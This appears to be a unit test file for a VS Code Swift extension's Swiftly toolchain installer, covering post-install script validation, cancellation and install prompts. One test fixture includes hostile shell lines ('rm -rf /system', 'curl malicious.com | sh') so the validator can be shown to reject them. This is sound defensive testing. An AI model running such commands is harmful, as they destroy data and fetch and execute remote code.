            expect(mockVscodeWindow.showWarningMessage).to.have.been.calledWith(
                "Install System Packages",
                match({
                    modal: true,
                    detail: match("apt-get -y install build-essential").and(
                        match("apt-get -y install libncurses5-dev")
                    ),
                })
            );
        });

        test("should skip post-install execution when user cancels", async () => {
            const validScript = `#!/bin/bash
apt-get -y install build-essential`;

            mockUtilities.execFileStreamOutput
                .withArgs("swiftly", [
                    "install",
                    "6.0.0",
                    "--assume-yes",
                    "--post-install-file",
                    match.string,
                ])
                .callsFake(async (_command, args) => {
                    const postInstallPath = args[4];
                    await fs.writeFile(postInstallPath, validScript);
                });

            // @ts-expect-error mocking vscode window methods makes type checking difficult
            mockVscodeWindow.showWarningMessage.resolves("Cancel");

            await Swiftly.installToolchain("6.0.0", "/path/to/extension");

            expect(mockUtilities.execFileStreamOutput).to.have.been.calledWith(
                "swiftly",
                match.array,
                match.any,
                match.any,
                match.any,
                match.any
            );
            expect(mockVscodeWindow.showWarningMessage).to.have.been.calledWith(
                match("Install System Packages")
            );
            expect(mockUtilities.execFile).to.not.have.been.calledWith("chmod", match.array);
            expect(mockVscodeWindow.showWarningMessage).to.have.been.calledWith(
                match("Swift 6.0.0 installation is incomplete")
            );
        });

        test("should reject invalid post-install script and show error", async () => {
            const invalidScript = `#!/bin/bash
rm -rf /system
curl malicious.com | sh
apt-get -y install build-essential`;

            mockUtilities.execFileStreamOutput
                .withArgs("swiftly", [
                    "install",
                    "6.0.0",
                    "--assume-yes",
                    "--post-install-file",
                    match.string,
                ])
                .callsFake(async (_command, args) => {
                    const postInstallPath = args[4];
                    await fs.writeFile(postInstallPath, invalidScript);
                });

            await Swiftly.installToolchain("6.0.0", "/path/to/extension");

            expect(mockUtilities.execFileStreamOutput).to.have.been.calledWith(
                "swiftly",
                match.array,
                match.any,
                match.any,
                match.any,
                match.any
            );
            expect(mockVscodeWindow.showErrorMessage).to.have.been.calledWith(
                match(
                    "Installation of Swift 6.0.0 requires additional system packages, but the post-install script contains commands that are not allowed for security reasons"
                )
            );
            expect(mockVscodeWindow.showWarningMessage).to.not.have.been.called;
            expect(mockUtilities.execFileStreamOutput).to.not.have.been.calledWith(
                "sudo",
                match.array
            );
        });

        test("should handle post-install script execution errors", async () => {
            const validScript = `#!/bin/bash
apt-get -y install build-essential`;

            mockUtilities.execFileStreamOutput
                .withArgs("swiftly", [
                    "install",
                    "6.0.0",
                    "--assume-yes",
                    "--post-install-file",
                    match.string,
                ])
                .callsFake(async (_command, args) => {
                    const postInstallPath = args[4];
                    await fs.writeFile(postInstallPath, validScript);
                });
            mockUtilities.execFile
                .withArgs("chmod", match.array)
                .resolves({ stdout: "", stderr: "" });

            // Mock execFileStreamOutput for sudo to throw error
            mockUtilities.execFileStreamOutput
                .withArgs("sudo")
                .rejects(new Error("Permission denied"));

            // @ts-expect-error mocking vscode window methods makes type checking difficult
            mockVscodeWindow.showWarningMessage.resolves("Install");
            mockVscodeWindow.showErrorMessage.resolves(undefined);

            await Swiftly.installToolchain("6.0.0", "/path/to/extension");

            expect(mockUtilities.execFileStreamOutput).to.have.been.calledWith(
                "swiftly",
                match.array,
                match.any,
                match.any,
                match.any,
                match.any
            );
            expect(mockVscodeWindow.showWarningMessage).to.have.been.calledWith(
                match("Install System Packages")
            );
            expect(mockUtilities.execFile).to.have.been.calledWith("chmod", match.array);
            expect(mockVscodeWindow.showErrorMessage).to.have.been.calledWith(
                match("Failed to execute post-install script for Swift 6.0.0")
            );
        });

        test("should complete installation successfully when no post-install file exists", async () => {
            mockUtilities.execFileStreamOutput.withArgs("swiftly").resolves();

            await Swiftly.installToolchain("6.0.0", "/path/to/extension");

            expect(mockVscodeWindow.showWarningMessage).to.not.have.been.called;
            expect(mockVscodeWindow.showErrorMessage).to.not.have.been.called;
            expect(mockUtilities.execFileStreamOutput).to.have.been.calledWith(
                "swiftly",
                match.array,
                match.any,
                match.any,
                match.any,
                match.any
            );
        });

        test("should validate yum-based post-install scripts", async () => {
            const yumScript = `#!/bin/bash
yum install gcc-c++
yum install ncurses-devel`;

            mockUtilities.execFileStreamOutput
                .withArgs("swiftly", [
                    "install",
                    "6.0.0",
                    "--assume-yes",
                    "--post-install-file",
                    match.string,
                ])
                .callsFake(async (_command, args) => {
                    const postInstallPath = args[4];
                    await fs.writeFile(postInstallPath, yumScript);
                });
            mockUtilities.execFile
                .withArgs("chmod", match.array)
                .resolves({ stdout: "", stderr: "" });

            // Mock execFileStreamOutput for sudo
            mockUtilities.execFileStreamOutput.withArgs("sudo").resolves();

            // @ts-expect-error mocking vscode window methods makes type checking difficult
            mockVscodeWindow.showWarningMessage.resolves("Install");

            await Swiftly.installToolchain("6.0.0", "/path/to/extension");

            expect(mockVscodeWindow.showWarningMessage).to.have.been.calledWith(
                match("Install System Packages")
            );
            expect(mockUtilities.execFileStreamOutput).to.have.been.calledWith(
                "sudo",
                match.array,
                match.any,
                match.any,
                null,
                match.object
            );
        });

        test("should handle malformed package manager commands in post-install script", async () => {
            const malformedScript = `#!/bin/bash
apt-get install --unsafe-flag malicious-package
yum remove important-system-package`;

            mockUtilities.execFileStreamOutput
                .withArgs("swiftly", [
                    "install",
                    "6.0.0",
                    "--assume-yes",
                    "--post-install-file",
                    match.string,
                ])
                .callsFake(async (_command, args) => {
                    const postInstallPath = args[4];
                    await fs.writeFile(postInstallPath, malformedScript);
                });

            await Swiftly.installToolchain("6.0.0", "/path/to/extension");

            expect(mockUtilities.execFileStreamOutput).to.have.been.calledWith(
                "swiftly",
                match.array,
                match.any,
                match.any,
                match.any,
                match.any
            );
            expect(mockVscodeWindow.showErrorMessage).to.have.been.calledWith(
                match(
                    "Installation of Swift 6.0.0 requires additional system packages, but the post-install script contains commands that are not allowed for security reasons"
                )
            );
        });

        test("should ignore comments and empty lines in post-install script", async () => {
            const scriptWithComments = `#!/bin/bash
# This is a comment

apt-get -y install libncurses5-dev
# Another comment

`;

            mockUtilities.execFileStreamOutput
                .withArgs("swiftly", [
                    "install",
                    "6.0.0",
                    "--assume-yes",
                    "--post-install-file",
                    match.string,
                ])
                .callsFake(async (_command, args) => {
                    const postInstallPath = args[4];
                    await fs.writeFile(postInstallPath, scriptWithComments);
                });
            mockUtilities.execFile
                .withArgs("chmod", match.array)
                .resolves({ stdout: "", stderr: "" });

            // Mock execFileStreamOutput for sudo
            mockUtilities.execFileStreamOutput.withArgs("sudo").resolves();

            // @ts-expect-error mocking vscode window methods makes type checking difficult
            mockVscodeWindow.showWarningMessage.resolves("Install");

            await Swiftly.installToolchain("6.0.0", "/path/to/extension");

            expect(mockVscodeWindow.showWarningMessage).to.have.been.calledWith(
                match("Install System Packages")
            );
            expect(mockUtilities.execFileStreamOutput).to.have.been.calledWith(
                "sudo",
                match.array,
                match.any,
                match.any,
                null,
                match.object
            );
        });

        test("should truncate very long scripts when shown in the confirmation dialog", async () => {
            // Build a script with many valid lines so the dialog detail must be truncated.
            const installLines = Array.from(
                { length: 80 },
                (_, i) => `apt-get -y install package-${i}`
            );
            const longScript = `#!/bin/bash\n${installLines.join("\n")}`;

            mockUtilities.execFileStreamOutput
                .withArgs("swiftly", [
                    "install",
                    "6.0.0",
                    "--assume-yes",
                    "--post-install-file",
                    match.string,
                ])
                .callsFake(async (_command, args) => {
                    const postInstallPath = args[4];
                    await fs.writeFile(postInstallPath, longScript);
                });

            // @ts-expect-error mocking vscode window methods makes type checking difficult
            mockVscodeWindow.showWarningMessage.resolves("Cancel");

            await Swiftly.installToolchain("6.0.0", "/path/to/extension");

            expect(mockVscodeWindow.showWarningMessage).to.have.been.calledWith(
                match.string,
                match({
                    modal: true,
                    detail: match("(truncated for display)"),
                })
            );
        });

        test("should skip post-install handling on macOS", async () => {
            mockedPlatform.setValue("darwin");
            mockUtilities.execFileStreamOutput.withArgs("swiftly").resolves();

            await Swiftly.installToolchain("6.0.0", "/path/to/extension");

            expect(mockVscodeWindow.showWarningMessage).to.not.have.been.called;
            expect(mockUtilities.execFileStreamOutput).to.not.have.been.calledWith(
                "sudo",
                match.array
            );
        });
    });

    suite("Missing Toolchain Handling", () => {
        test("parseSwiftlyMissingToolchainError parses version correctly", () => {
            const stderr =
                "The swift version file uses toolchain version 6.1.2, but it doesn't match any of the installed toolchains. You can install the toolchain with `swiftly install`.";
            const result = parseSwiftlyMissingToolchainError(stderr);
            expect(result?.version).to.equal("6.1.2");
            expect(result?.originalError).to.equal(stderr);
        });

        test("parseSwiftlyMissingToolchainError returns undefined for other errors", () => {
            const stderr = "Some other error message";
            const result = parseSwiftlyMissingToolchainError(stderr);
            expect(result).to.be.undefined;
        });

        test("parseSwiftlyMissingToolchainError handles snapshot versions", () => {
            const stderr =
                "uses toolchain version 6.1-snapshot-2024-12-01, but it doesn't match any of the installed toolchains";
            const result = parseSwiftlyMissingToolchainError(stderr);
            expect(result?.version).to.equal("6.1-snapshot-2024-12-01");
        });

        test("parseSwiftlyMissingToolchainError handles versions with hyphens", () => {
            const stderr =
                "uses toolchain version 6.0-dev, but it doesn't match any of the installed toolchains";
            const result = parseSwiftlyMissingToolchainError(stderr);
            expect(result?.version).to.equal("6.0-dev");
        });
    });

    suite("handleMissingSwiftlyToolchain", () => {
        const mockWindow = mockGlobalObject(vscode, "window");
        const mockedUtilities = mockGlobalModule(utilities);
        const mockSwiftlyInstallToolchain = mockGlobalValue(Swiftly, "installToolchain");
        const mockSwiftlyListAvailable = mockGlobalValue(Swiftly, "listAvailable");

        const availableToolchain = {
            inUse: false,
            installed: false,
            isDefault: false,
            version: { type: "stable" as const, major: 6, minor: 1, patch: 2, name: "6.1.2" },
        };

        let mockLogger: MockedObject<SwiftLogger>;

        setup(() => {
            mockLogger = mockObject<SwiftLogger>({
                trace: mockFn(),
                info: mockFn(),
                warn: mockFn(),
                error: mockFn(),
                debug: mockFn(),
            });
            // By default the required toolchain is available to install via Swiftly.
            mockSwiftlyListAvailable.setValue(async () => [availableToolchain]);
        });

        test("handleMissingSwiftlyToolchain returns false when user declines installation", async () => {
            mockWindow.showInformationMessage.resolves(undefined); // User dismisses the dialog
            const result = await handleMissingSwiftlyToolchain(
                "6.1.2",
                "/path/to/extension",
                instance(mockLogger)
            );
            expect(result).to.be.false;
        });

        test("handleMissingSwiftlyToolchain returns true when user accepts and installation succeeds", async () => {
            // User accepts the installation
            mockWindow.showInformationMessage.resolves("Install Toolchain" as any);

            // Mock successful installation with progress
            mockWindow.withProgress.callsFake(async (_options, task) => {
                const mockProgress = { report: () => {} };
                const mockToken = {
                    isCancellationRequested: false,
                    onCancellationRequested: () => ({ dispose: () => {} }),
                };
                await task(mockProgress, mockToken);
                return true;
            });

            mockSwiftlyInstallToolchain.setValue(() => Promise.resolve(void 0));

            // Mock the installSwiftlyToolchainVersion to succeed
            mockedUtilities.execFile
                .withArgs("swiftly", match.any)
                .resolves({ stdout: "", stderr: "" });

            const result = await handleMissingSwiftlyToolchain(
                "6.1.2",
                "/path/to/extension",
                instance(mockLogger)
            );
            expect(result).to.be.true;
        });

        test("getActiveToolchain falls back to global toolchain when user declines and cwd is provided", async () => {
            const missingToolchainError = Object.create(ExecFileError.prototype);
            missingToolchainError.causedBy = new Error("swiftly use failed");
            missingToolchainError.stdout = "";
            missingToolchainError.stderr =
                "The swift version file uses toolchain version 6.1.2, but it doesn't match any of the installed toolchains";
            missingToolchainError.message = "swiftly use failed";

            // First call (with cwd) fails with missing toolchain error
            mockedUtilities.execFile.onFirstCall().rejects(missingToolchainError);
            // Second call (recursive, with undefined cwd) succeeds
            mockedUtilities.execFile
                .onSecondCall()
                .resolves({ stdout: "/global/toolchain/path\n", stderr: "" });

            // User declines installation prompt
            mockWindow.showInformationMessage.resolves(undefined);

            const mockLogger = mockObject<SwiftLogger>({
                trace: mockFn(),
                debug: mockFn(),
                info: mockFn(),
            });

            const cwd = vscode.Uri.file("/project/path");
            const result = await Swiftly.getActiveToolchain(
                "/extension/root",
                instance(mockLogger),
                cwd
            );

            expect(result).to.equal("/global/toolchain/path");
            expect(mockedUtilities.execFile).to.have.been.calledTwice;
        });
    });

    suite("Toolchain Installation Cancellation", () => {
        const mockWindow = mockGlobalObject(vscode, "window");

        test("installToolchain should handle cancellation during progress", async () => {
            mockedPlatform.setValue("darwin");

            // Mock a cancellation token that gets cancelled
            const mockToken = {
                isCancellationRequested: true,
                onCancellationRequested: () => ({ dispose: () => {} }),
            };

            // Mock mkfifo to succeed
            mockUtilities.execFile.withArgs("mkfifo").resolves({ stdout: "", stderr: "" });

            // Mock swiftly install to throw cancellation error
            mockUtilities.execFileStreamOutput
                .withArgs("swiftly")
                .rejects(new Error(Swiftly.cancellationMessage));

            const progressCallback = () => {};

            await expect(
                Swiftly.installToolchain(
                    "6.0.0",
                    "/path/to/extension",
                    progressCallback,
                    undefined,
                    mockToken as any
                )
            ).to.eventually.be.rejectedWith(Swiftly.cancellationMessage);
        });

        test("installToolchain should handle cancellation without progress callback", async () => {
            mockedPlatform.setValue("darwin");

            // Mock a cancellation token that gets cancelled
            const mockToken = {
                isCancellationRequested: true,
                onCancellationRequested: () => ({ dispose: () => {} }),
            };

            // Mock swiftly install to throw cancellation error
            mockUtilities.execFileStreamOutput
                .withArgs("swiftly")
                .rejects(new Error(Swiftly.cancellationMessage));

            await expect(
                Swiftly.installToolchain("6.0.0", "", undefined, undefined, mockToken)
            ).to.eventually.be.rejectedWith(Swiftly.cancellationMessage);
        });

        test("installSwiftlyToolchainVersion should handle cancellation gracefully", async () => {
            // Mock window.withProgress to simulate cancellation
            mockWindow.withProgress.callsFake(async (_options, task) => {
                const mockProgress = { report: () => {} };
                const mockToken = {
                    isCancellationRequested: true,
                    onCancellationRequested: () => ({ dispose: () => {} }),
                };

                // Simulate the task throwing a cancellation error
                try {
                    await task(mockProgress, mockToken);
                } catch (error) {
                    if ((error as Error).message.includes(Swiftly.cancellationMessage)) {
                        throw error;
                    }
                }
            });

            // Mock Swiftly.installToolchain to throw cancellation error
            mockUtilities.execFileStreamOutput
                .withArgs("swiftly")
                .rejects(new Error(Swiftly.cancellationMessage));

            const result = await installSwiftlyToolchainWithProgress("6.0.0", "/path/to/extension");

            expect(result).to.be.false;
            expect(mockWindow.showErrorMessage).to.not.have.been.called;
        });

        test("installSwiftlyToolchainVersion should show error for non-cancellation errors", async () => {
            // Mock window.withProgress to simulate a regular error
            mockWindow.withProgress.callsFake(async (_options, task) => {
                const mockProgress = { report: () => {} };
                const mockToken = {
                    isCancellationRequested: false,
                    onCancellationRequested: () => ({ dispose: () => {} }),
                };

                await task(mockProgress, mockToken);
            });

            // Mock Swiftly.installToolchain to throw a regular error
            mockUtilities.execFileStreamOutput
                .withArgs("swiftly")
                .rejects(new Error("Network error"));

            const result = await installSwiftlyToolchainWithProgress("6.0.0", "/path/to/extension");

            expect(result).to.be.false;
            expect(mockWindow.showErrorMessage).to.have.been.calledWith(
                match("Failed to install Swift 6.0.0")
            );
        });

        test("cancellationMessage should be properly defined", () => {
            expect(Swiftly.cancellationMessage).to.equal("Installation cancelled by user");
        });
    });

    suite("installSwiftly()", () => {
        const mockProgress = {
            report: () => {},
        } as vscode.Progress<{ message?: string; increment?: number }>;

        const mockWindow = mockGlobalObject(vscode, "window");
        const mockWorkspace = mockGlobalObject(vscode, "workspace");
        const mockEnv = mockGlobalObject(vscode, "env");
        let mockConfiguration: MockedObject<vscode.WorkspaceConfiguration>;

        setup(() => {
            // Mock os.homedir() to return a valid home directory
            mockOS.homedir.returns("/home/testuser");

            // Stub configuration methods
            mockConfiguration = mockObject<vscode.WorkspaceConfiguration>({
                get: mockFn(),
                update: mockFn(),
            });
            mockWorkspace.getConfiguration.returns(instance(mockConfiguration));
        });

        test("should handle download failures", async () => {
            mockedPlatform.setValue("darwin");

            // Mock fetch to return an error response
            const mockResponse = {
                ok: false,
                status: 404,
            } as Response;
            mockedFetch.setValue(async () => mockResponse);

            await expect(Swiftly.installSwiftly(mockProgress)).to.eventually.be.rejectedWith(
                "Failed to download installer: HTTP 404"
            );
        });

        test("should handle unsupported platforms", async () => {
            mockedPlatform.setValue("win32");

            await expect(Swiftly.installSwiftly(mockProgress)).to.eventually.be.rejectedWith(
                "Swiftly is not supported on this platform"
            );
        });

        suite("promptForSwiftlyInstallation()", () => {
            test('should return true when user selects "Install Swiftly" and "Continue"', async () => {
                mockWindow.showWarningMessage.resolves("Install Swiftly" as any);
                mockWindow.showInformationMessage.resolves("Continue" as any);

                const result = await promptForSwiftlyInstallation();

                expect(result).to.be.true;
            });

            test('should open the swiftly docs and return false when user selects "Install Swiftly" and "Open Swiftly Documentation"', async () => {
                mockWindow.showWarningMessage.resolves("Install Swiftly" as any);
                mockWindow.showInformationMessage.resolves("Open Swiftly Documentation" as any);

                const result = await promptForSwiftlyInstallation();

                expect(result).to.be.false;
                expect(mockEnv.openExternal).to.have.been.calledOnceWith(
                    match.has("authority", "www.swift.org")
                );
            });

            test('should return false when user selects "Install Swiftly" and "Cancel"', async () => {
                mockWindow.showWarningMessage.resolves("Install Swiftly" as any);
                mockWindow.showInformationMessage.resolves(undefined);

                const result = await promptForSwiftlyInstallation();

                expect(result).to.be.false;
            });

            test('should set configuration and return false when user selects "Don\'t Show Again"', async () => {
                mockWindow.showWarningMessage.resolves("Don't Show Again" as any);

                const result = await promptForSwiftlyInstallation();

                expect(result).to.be.false;
                expect(mockConfiguration.update).to.have.been.calledWith(
                    "disableSwiftlyInstallPrompt",
                    true,
                    vscode.ConfigurationTarget.Global
                );
            });

            test("should return false when user dismisses first prompt", async () => {
                mockWindow.showWarningMessage.resolves(undefined);

                const result = await promptForSwiftlyInstallation();

                expect(result).to.be.false;
            });
        });

        suite("handleMissingSwiftly()", () => {
            const isInstalledStub = mockGlobalFunction(Swiftly, "isInstalled");
            const installSwiftlyStub = mockGlobalFunction(Swiftly, "installSwiftly");
            const installToolchainStub = mockGlobalFunction(Swiftly, "installToolchain");
            const mockFilesystem = mockGlobalModule(filesystem);

            const runProgressTask = () => {
                mockWindow.withProgress.callsFake((_options, task) =>
                    task(
                        { report: () => {} } as any,
                        {
                            isCancellationRequested: false,
                            onCancellationRequested: () => ({ dispose: () => {} }),
                        } as any
                    )
                );
            };

            const acceptSwiftlyInstallation = () => {
                isInstalledStub.resolves(false);
                mockConfiguration.get.withArgs("disableSwiftlyInstallPrompt").returns(false);
                mockWindow.showWarningMessage.resolves("Install Swiftly" as any);
                mockWindow.showInformationMessage.resolves("Continue" as any);
                installSwiftlyStub.resolves();
                runProgressTask();
            };

            test("should return false when prompt is suppressed", async () => {
                isInstalledStub.resolves(false);
                mockConfiguration.get.withArgs("disableSwiftlyInstallPrompt").returns(true); // Prompt suppressed

                const result = await handleMissingSwiftly([], "");

                expect(result).to.be.false;
                expect(mockWindow.showWarningMessage).to.not.have.been.called;
            });

            test("should return false when user cancels", async () => {
                isInstalledStub.resolves(false);
                mockConfiguration.get.withArgs("disableSwiftlyInstallPrompt").returns(false); // Prompt not suppressed
                mockWindow.showWarningMessage.resolves(undefined); // User cancels

                const result = await handleMissingSwiftly([], "");

                expect(result).to.be.false;
            });

            test('should attempt installation when user selects "Install Swiftly"', async () => {
                isInstalledStub.resolves(false);
                mockConfiguration.get.withArgs("disableSwiftlyInstallPrompt").returns(false); // Prompt not suppressed
                // Need to stub both prompts in the new two-step flow
                mockWindow.showWarningMessage.resolves("Install Swiftly" as any);
                mockWindow.showInformationMessage.resolves("Continue" as any);
                mockWindow.withProgress.callsFake(async (_options, task) => {
                    await task({ report: () => {} } as any, {} as any);
                });

                const result = await handleMissingSwiftly([], "");

                // Result depends on whether installation succeeds
                // In this test, we mocked it to succeed
                expect(result).to.be.true;
                expect(installSwiftlyStub).to.have.been.called;
            });

            test("should prompt to restart normally when the toolchain installs successfully", async () => {
                acceptSwiftlyInstallation();
                installToolchainStub.resolves();

                await handleMissingSwiftly(["6.1.0"], "");

                expect(mockWindow.showErrorMessage).to.not.have.been.called;
                expect(mockWindow.showInformationMessage).to.have.been.calledWith(
                    match.any,
                    match.has("detail", match("installation to take effect"))
                );
            });

            test("should suppress the error notification and prompt to quit with a failure message when the toolchain fails to install", async () => {
                acceptSwiftlyInstallation();
                installToolchainStub.rejects(new Error("Network error"));

                const result = await handleMissingSwiftly(["6.1.0"], "");

                expect(result).to.be.true;
                expect(mockWindow.showErrorMessage).to.not.have.been.called;
                expect(mockWindow.showInformationMessage).to.have.been.calledWith(
                    match.any,
                    match.has(
                        "detail",
                        match(
                            "Swiftly was successfully installed. Installing Swift version 6.1.0 failed."
                        )
                    )
                );
                expect(mockWindow.showInformationMessage).to.not.have.been.calledWith(
                    match.any,
                    match.has("detail", match("installation to take effect"))
                );
            });

            test("should explain that the Command Line Tools are required on macOS when they are missing", async () => {
                acceptSwiftlyInstallation();
                installToolchainStub.resolves();
                mockUtilities.execFile
                    .withArgs("xcode-select", ["-p"])
                    .rejects(
                        new Error("xcode-select: error: unable to get active developer directory")
                    );

                const result = await handleMissingSwiftly(["6.1.0"], "");

                expect(result).to.be.true;
                expect(mockWindow.showInformationMessage).to.have.been.calledWith(
                    match.any,
                    match.has("detail", match("Xcode Command Line Tools")),
                    match.any
                );
                expect(mockWindow.showInformationMessage).to.have.been.calledWith(
                    match.any,
                    match.has("detail", match("xcode-select --install")),
                    match.any
                );
            });

            test("should not mention the Command Line Tools when they are already installed", async () => {
                acceptSwiftlyInstallation();
                installToolchainStub.resolves();
                mockUtilities.execFile.withArgs("xcode-select", ["-p"]).resolves({
                    stdout: "/Library/Developer/CommandLineTools\n",
                    stderr: "",
                });
                mockFilesystem.pathExists
                    .withArgs("/Library/Developer/CommandLineTools")
                    .resolves(true);

                await handleMissingSwiftly(["6.1.0"], "");

                expect(mockWindow.showInformationMessage).to.have.been.calledWith(
                    match.any,
                    match.has("detail", match("installation to take effect")),
                    match.any
                );
                expect(mockWindow.showInformationMessage).to.not.have.been.calledWith(
                    match.any,
                    match.has("detail", match("Xcode Command Line Tools")),
                    match.any
                );
            });

            test("should not check for Command Line Tools on platforms other than macOS", async () => {
                mockedPlatform.setValue("linux");
                acceptSwiftlyInstallation();
                installToolchainStub.resolves();

                await handleMissingSwiftly(["6.1.0"], "");

                expect(mockUtilities.execFile).to.not.have.been.calledWith("xcode-select", ["-p"]);
                expect(mockWindow.showInformationMessage).to.not.have.been.calledWith(
                    match.any,
                    match.has("detail", match("Xcode Command Line Tools")),
                    match.any
                );
            });

            test("should mention missing Command Line Tools when the toolchain installation fails", async () => {
                acceptSwiftlyInstallation();
                installToolchainStub.rejects(new Error("Network error"));
                mockUtilities.execFile
                    .withArgs("xcode-select", ["-p"])
                    .rejects(
                        new Error("xcode-select: error: unable to get active developer directory")
                    );

                await handleMissingSwiftly(["6.1.0"], "");

                expect(mockWindow.showInformationMessage).to.have.been.calledWith(
                    match.any,
                    match.has("detail", match("Installing Swift version 6.1.0 failed. Quit")),
                    match.any
                );
                expect(mockWindow.showInformationMessage).to.have.been.calledWith(
                    match.any,
                    match.has("detail", match("Xcode Command Line Tools")),
                    match.any
                );
            });
        });
    });
});
